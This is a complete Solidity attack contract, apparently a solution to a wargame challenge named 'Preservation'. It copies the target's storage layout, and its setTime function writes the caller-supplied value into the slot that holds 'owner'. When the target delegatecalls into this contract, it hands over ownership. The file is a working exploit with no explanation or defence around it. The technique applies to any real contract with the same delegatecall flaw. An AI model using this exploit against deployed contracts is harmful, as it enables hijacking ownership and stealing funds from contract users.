// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

contract PreservationAttack {
    // Mirror Preservation's exact storage layout for Slots 0, 1, and 2
    address public timeZone1Library; // SLOT 0
    address public timeZone2Library; // SLOT 1
    address public owner; // SLOT 2

    function setTime(uint256 _time) public {
        owner = address(uint160(_time));
    }
}
